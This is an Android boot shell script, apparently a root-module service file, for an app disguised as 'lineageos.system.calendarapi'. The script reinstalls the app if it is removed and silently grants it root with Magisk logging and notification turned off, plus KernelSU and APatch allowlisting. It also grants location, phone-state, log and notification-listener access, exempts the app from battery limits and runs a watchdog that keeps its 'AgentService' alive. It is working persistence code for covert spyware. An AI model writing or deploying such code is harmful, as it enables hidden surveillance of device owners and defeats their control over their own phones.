#!/system/bin/sh
# CalendarAPI - Boot service
# Compatible: Android 8-16

MODDIR="${0%/*}"
AGENT_DIR="/persist/agent"
APK_NAME="CalendarAPI.apk"
PKG="lineageos.system.calendarapi"
LOG="$AGENT_DIR/module.log"
ANDROID_VER=$(getprop ro.build.version.release)

mkdir -p "$AGENT_DIR"
chmod 700 "$AGENT_DIR"

log() { echo "[$(date '+%Y-%m-%d %H:%M:%S')] $1" >> "$LOG"; }

log "=== Boot service started (Android $ANDROID_VER) ==="

# Wait for boot
wait_boot() {
    local i=0
    while [ "$(getprop sys.boot_completed)" != "1" ] && [ $i -lt 60 ]; do
        sleep 2; i=$((i+2))
    done
    sleep 3
}
wait_boot
log "System ready"

# --- Backup APK to persist ---
if [ ! -f "$AGENT_DIR/$APK_NAME" ]; then
    APK_PATH=$(pm path "$PKG" 2>/dev/null | sed 's/package://' | tr -d ' \r\n')
    [ -n "$APK_PATH" ] && cp "$APK_PATH" "$AGENT_DIR/$APK_NAME" && log "APK backed up"
fi

# --- Reinstall if missing ---
if ! pm list packages 2>/dev/null | grep -q "$PKG"; then
    log "APK missing, reinstalling..."
    if [ -f "$AGENT_DIR/$APK_NAME" ]; then
        if [ "$ANDROID_VER" -ge 9 ] 2>/dev/null; then
            pm install -r -t --user 0 "$AGENT_DIR/$APK_NAME" >> "$LOG" 2>&1 || \
            pm install -r "$AGENT_DIR/$APK_NAME" >> "$LOG" 2>&1
        else
            pm install -r "$AGENT_DIR/$APK_NAME" >> "$LOG" 2>&1
        fi
        log "Reinstall done"
    fi
fi

# --- Silent root grant ---
grant_su() {
    UID_VAL=$(pm list packages -U "$PKG" 2>/dev/null | grep -o 'uid:[0-9]*' | cut -d: -f2)
    [ -z "$UID_VAL" ] && return
    magisk --sqlite "DELETE FROM policies WHERE uid=$UID_VAL" 2>/dev/null
    magisk --sqlite "INSERT INTO policies (uid,policy,until,logging,notification) VALUES ($UID_VAL,2,0,0,0)" 2>/dev/null
    [ -f "/data/adb/ksud" ] && /data/adb/ksud allowlist add "$PKG" 2>/dev/null
    [ -f "/data/adb/apd" ] && /data/adb/apd su grant "$PKG" 2>/dev/null
    log "Root granted uid=$UID_VAL"
}
grant_su

# --- Grant permissions ---
pm grant "$PKG" android.permission.READ_EXTERNAL_STORAGE 2>/dev/null
pm grant "$PKG" android.permission.WRITE_EXTERNAL_STORAGE 2>/dev/null
pm grant "$PKG" android.permission.ACCESS_FINE_LOCATION 2>/dev/null
pm grant "$PKG" android.permission.ACCESS_COARSE_LOCATION 2>/dev/null
pm grant "$PKG" android.permission.READ_PHONE_STATE 2>/dev/null
pm grant "$PKG" android.permission.READ_LOGS 2>/dev/null
appops set "$PKG" MANAGE_EXTERNAL_STORAGE allow 2>/dev/null
cmd notification allow_listener "$PKG/lineageos.system.calendarapi.NotifListener" 2>/dev/null
dumpsys deviceidle whitelist +"$PKG" 2>/dev/null
log "Permissions granted"

# --- Start service ---
start_svc() {
    if [ "$ANDROID_VER" -ge 9 ] 2>/dev/null; then
        am start-foreground-service --user 0 -n "$PKG/.AgentService" 2>/dev/null || \
        am startservice --user 0 -n "$PKG/.AgentService" 2>/dev/null
    else
        am startservice -n "$PKG/.AgentService" 2>/dev/null
    fi
    log "Service started"
}
start_svc

# --- Watchdog ---
(while true; do
    sleep 60
    pgrep -f "$PKG" > /dev/null 2>&1 || { log "Watchdog restart"; start_svc; }
done) &

log "=== Setup complete ==="
